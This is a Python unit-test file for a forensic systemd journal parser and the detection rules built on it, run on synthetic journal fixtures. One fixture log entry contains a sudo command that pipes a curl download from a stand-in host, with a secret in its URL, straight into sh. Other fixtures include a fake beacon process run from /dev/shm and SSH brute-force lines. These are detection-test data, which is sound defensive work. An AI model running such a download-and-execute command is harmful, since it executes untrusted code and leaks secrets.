"""systemd journal reader on SYNTHETIC files (tests/fixtures/journalfix.py) and, when ARGUS_JOURNAL_SAMPLE names it, on a real public
journal (plaso test data system.journal, sha256 pinned in CI) cross-checked against journalctl beforehand."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[1] / "fixtures"), str(Path(__file__).resolve().parents[2] / "packages" / "core")]
import journalfix as F  # noqa: E402
from argus_core.engine import journal_rules as JRR  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import journal as J  # noqa: E402

ENTRIES = [(F.us(2024, 3, 1, 10), F.sshd("Failed password for root from 93.184.216.34 port 4000 ssh2")),
           (F.us(2024, 3, 1, 10, 0, 1), {"MESSAGE": "hello", "SYSLOG_IDENTIFIER": "app", "BIN": b"\x00\xff\x01"}),
           (F.us(2024, 3, 1, 10, 0, 2), {"MESSAGE": "x" * 300, "SYSLOG_IDENTIFIER": "app"})]


class Parse(unittest.TestCase):
    def check(self, data):
        j = J.parse(data)
        self.assertEqual((j["kind"], j["source"], len(j["entries"]), j["header_entries"], j["errors"]), ("systemd_journal", "entry_array", 3, 3, []))
        e = j["entries"][0]
        self.assertEqual((e["seqnum"], e["time"], e["fields"]["SYSLOG_IDENTIFIER"], e["boot_id"]), (1, "2024-03-01T10:00:00.000000Z", "sshd", "22" * 16))
        self.assertEqual(j["entries"][2]["fields"]["MESSAGE"], "x" * 300)
        return j

    def test_plain_xz_lz4_compact(self):
        self.assertEqual(self.check(F.build(ENTRIES))["incompatible_flags"], [])
        self.assertEqual(self.check(F.build(ENTRIES, compression="xz"))["incompatible_flags"], ["compressed_xz"])
        self.assertEqual(self.check(F.build(ENTRIES, compression="lz4"))["incompatible_flags"], ["compressed_lz4"])
        self.assertEqual(self.check(F.build(ENTRIES, compression="lz4", compact=True))["incompatible_flags"], ["compressed_lz4", "compact"])

    def test_lz4_block(self):
        self.assertEqual(J.lz4_block(F.lz4_with_match(b"ab"), 15), b"ab" + b"b" * 12 + b"!")
        self.assertEqual(J.lz4_block(F.lz4_literals(b"y" * 600), 600), b"y" * 600)
        for bad, n in ((b"\x20a", 2), (F.lz4_with_match(b"ab"), 14), (b"\x18ab\x09\x00", 20)):
            with self.assertRaises(ValueError):
                J.lz4_block(bad, n)

    def test_zstd_is_counted_not_guessed(self):
        j = J.parse(F.build(ENTRIES[:1], compression="zstd"))
        self.assertEqual((j["zstd_fields"], j["entries"][0]["fields"], j["entries"][0]["unread_fields"]), (7, {}, 7))

    def test_broken_index_falls_back_to_object_scan(self):
        j = J.parse(F.build(ENTRIES, break_array=True))
        self.assertEqual((j["source"], len(j["entries"])), ("object_scan", 3))
        self.assertTrue(j["errors"])

    def test_refusals(self):
        with self.assertRaisesRegex(ValueError, "not a systemd journal"):
            J.parse(b"\x00" * 400)
        bad = bytearray(F.build(ENTRIES))
        bad[12] |= 0x40
        with self.assertRaisesRegex(ValueError, "unknown incompatible"):
            J.parse(bytes(bad))
        with self.assertRaises(ValueError):
            J.parse(b"LPKSHHRH" + b"\x00" * 300)

    def test_classify(self):
        self.assertEqual(classify_head(F.build(ENTRIES)[:2048], 9000)["evidence_type"], "linux_journal")
        self.assertNotEqual(classify_head(b"LPKSHHRH" + b"\x00" * 8 + b"\x09" + b"\x00" * 100, 200)["evidence_type"], "linux_journal")


class Digest(unittest.TestCase):
    def test_rules_inputs(self):
        es = [(F.us(2024, 3, 1, 10, 0, i), F.sshd(f"Failed password for invalid user u{i} from 93.184.216.34 port {4000 + i} ssh2")) for i in range(6)]
        es.append((F.us(2024, 3, 1, 10, 1), F.sshd("Accepted password for admin from 93.184.216.34 port 4100 ssh2")))
        es.append((F.us(2024, 3, 1, 10, 2), {"MESSAGE": "admin : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/bash -c curl http://x.example/a?k=SECRET | sh",
                                             "SYSLOG_IDENTIFIER": "sudo"}))
        es.append((F.us(2024, 3, 1, 10, 3), {"MESSAGE": "new user: name=backup2, UID=1001, GID=1001", "SYSLOG_IDENTIFIER": "useradd"}))
        es.append((F.us(2024, 3, 1, 10, 4), {"MESSAGE": "beacon", "_EXE": "/dev/shm/.x", "_COMM": ".x", "_CMDLINE": "/dev/shm/.x -c 93.184.216.34"}))
        d = JRR.digest(J.parse(F.build(es)))
        self.assertEqual((d["ssh_failed"][0]["count"], d["ssh_accepted"][0]["failures_before"], d["users_created"][0]["user"]), (6, 6, "backup2"))
        self.assertEqual({c["class"] for c in d["command_classes"]}, {"download_and_execute"})
        self.assertNotIn("SECRET", str(d))
        self.assertEqual(d["writable_exe"][0]["exe"], "/dev/shm/.x")
        self.assertEqual([t["kind"] for t in d["timeline"]], ["linux.journal_ssh_login", "linux.journal_sudo", "linux.journal_user_created"])


SAMPLE = os.environ.get("ARGUS_JOURNAL_SAMPLE")
SHA = "067a624d7d46c6c1786f4244a6913147ac21d0fb0d51c9be6be004fff0629b8e"


@unittest.skipUnless(SAMPLE, "set ARGUS_JOURNAL_SAMPLE to the plaso system.journal test file")
class Reference(unittest.TestCase):
    """Expected values were read from the file with journalctl --file ... -o json."""
    def test_against_journalctl(self):
        data = Path(SAMPLE).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), SHA)
        j = J.parse(data)
        self.assertEqual((len(j["entries"]), j["source"], j["errors"], j["incompatible_flags"], j["state"]), (2101, "entry_array", [], ["compressed_xz"], "online"))
        a, z = j["entries"][0], j["entries"][-1]
        self.assertEqual((a["seqnum"], a["realtime_us"], a["fields"]["MESSAGE"]), (4585, 1485510055913258, "Started User Manager for UID 1000."))
        self.assertEqual((z["seqnum"], z["realtime_us"], z["fields"]["SYSLOG_IDENTIFIER"]), (6736, 1486398282140470, "sudo"))
        d = JRR.digest(j)
        self.assertEqual((d["identifiers"][0], d["boots"]), (("CRON", 840), 1))


if __name__ == "__main__":
    unittest.main()
